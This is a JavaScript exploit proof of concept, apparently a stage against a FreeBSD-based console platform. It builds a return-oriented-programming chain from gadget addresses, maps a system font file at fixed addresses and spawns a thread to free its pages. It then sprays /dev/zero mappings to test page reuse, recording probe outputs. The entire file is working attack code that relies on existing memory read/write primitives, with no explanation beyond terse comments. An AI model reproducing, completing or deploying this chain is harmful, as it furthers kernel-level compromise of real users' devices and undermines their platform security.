// free_stack v4: MAP_SHARED vnode mapping (no shadow) + anon top page for the
// thread sentinel/chain. Frees font pindexes 0..3; marker proves the thread
// ran; a /dev/zero spray tests page reuse.
const BASE = 0x4000000000;
const FONT_LEN = 0x13000;
const ANON_TOP = BASE + FONT_LEN; // 0x400013000
const CHAIN = BASE + 0x14000;
const SPRAY = 0x4100000000;
const SPRAY_LEN = 0x20000;

function poc_run() {
  const b = Number(native_context.targets.errno_fn) - OFFSETS.lk_errno;
  const t = native_context.targets;
  const S = (rva) => b + rva;
  const w = (a, v) => write64(a, v);
  const m = (n) => { const p = malloc(n); for (let i = 0; i < n; i++) write8(p + i, 0); return p; };
  const str = (s) => { const p = malloc(s.length + 1); for (let i = 0; i < s.length; i++) write8(p + i, s.charCodeAt(i) & 0xff); write8(p + s.length, 0); return p; };

  const marker = m(8);
  const chain = m(0x100);
  let ci = 0;
  const e = (x) => { w(chain + ci * 8, x); ci++; };
  const pr = (g, x) => { e(g); e(x); };
  pr(t.pop_rax, 0x14);
  pr(t.pop_rdi, 0); pr(t.pop_rsi, 0); pr(t.pop_rdx, 0);
  pr(t.pop_rcx, 0); pr(t.pop_r8, 0); pr(t.pop_r9, 0);
  e(t.syscall_wrapper);
  pr(t.pop_rdi, marker);
  e(t.store_rax);
  pr(t.pop_rax, 0x26c);
  pr(t.pop_rdi, 0); pr(t.pop_rsi, 0); pr(t.pop_rdx, 0);
  pr(t.pop_rcx, 0); pr(t.pop_r8, 0); pr(t.pop_r9, 0);
  e(t.syscall_wrapper);
  e(S(0x1b6d0));
  const chain_len = ci * 8;

  const sv = m(8), p = m(0x68), tl = m(0x40), ct = m(8), pt = m(8), ts = m(0x10);
  const vecpre = m(8), vecpost = m(8);
  w(ts, 0); w(ts + 8, 50000000);
  w(p + 0x00, t.pop_rax);
  w(p + 0x08, 0);
  w(p + 0x10, BASE);
  w(p + 0x18, 0x14000);
  w(p + 0x20, tl); w(p + 0x28, 0);
  w(p + 0x30, ct); w(p + 0x38, pt);

  globalThis.PROBE_OUTPUTS = [
    { tag: 'marker', addr: marker, length: 8 },
    { tag: 'map0', addr: BASE, length: 0x40 },
    { tag: 'map1000', addr: BASE + 0x1000, length: 0x40 },
    { tag: 'spray0', addr: SPRAY, length: 0x40 },
    { tag: 'chainmap', addr: CHAIN, length: 0x40 },
    { tag: 'vecpre', addr: vecpre, length: 8 },
    { tag: 'vecpost', addr: vecpost, length: 8 },
  ];

  return [
    { address: S(0x1cb00), args: [1, 1, 0, sv], tag: 'socketpair' },
    { address: S(0x1bed0), args: [str('/RY4BD8rpuW/common/font/SST-Roman.otf'), 0, 0], tag: 'open_font' },
    { address: S(0x1d450), args: [BASE, FONT_LEN, 1, 0x11, 9, 0], tag: 'mmap_font_shared' },
    { address: S(0x1d450), args: [ANON_TOP, 0x2000, 3, 0x1012, -1, 0], tag: 'mmap_top_anon' },
    { address: S(0x1b830), args: [5, chain, chain_len], tag: 'write_chain' },
    { address: S(0x1b8d0), args: [8, CHAIN, chain_len], tag: 'read_chain' },
    { address: S(0x1be90), args: [BASE, 0x1000, vecpre], tag: 'mincore_pre' },
    { address: S(0x1d470), args: [p, 0x68], tag: 'thr_new' },
    { address: S(0x1d150), args: [ts, 0], tag: 'sleep_50ms' },
    { address: S(0x1be90), args: [BASE, 0x1000, vecpost], tag: 'mincore_post' },
    { address: S(0x1bed0), args: [str('/dev/zero'), 0, 0], tag: 'open_zero' },
    { address: S(0x1d450), args: [SPRAY, SPRAY_LEN, 3, 0x1012, -1, 0], tag: 'mmap_spray' },
    { address: S(0x1b8d0), args: [10, SPRAY, SPRAY_LEN], tag: 'read_zero_spray' },
    { address: S(0x1cb80), args: [BASE, 0x1000, 1], tag: 'mprot_font' },
    { address: S(0x1cb80), args: [CHAIN, 0x1000, 3], tag: 'mprot_chain' },
    { rax: 0x14, address: t.syscall_wrapper, args: [], tag: 'getpid_ctl' },
  ];
}
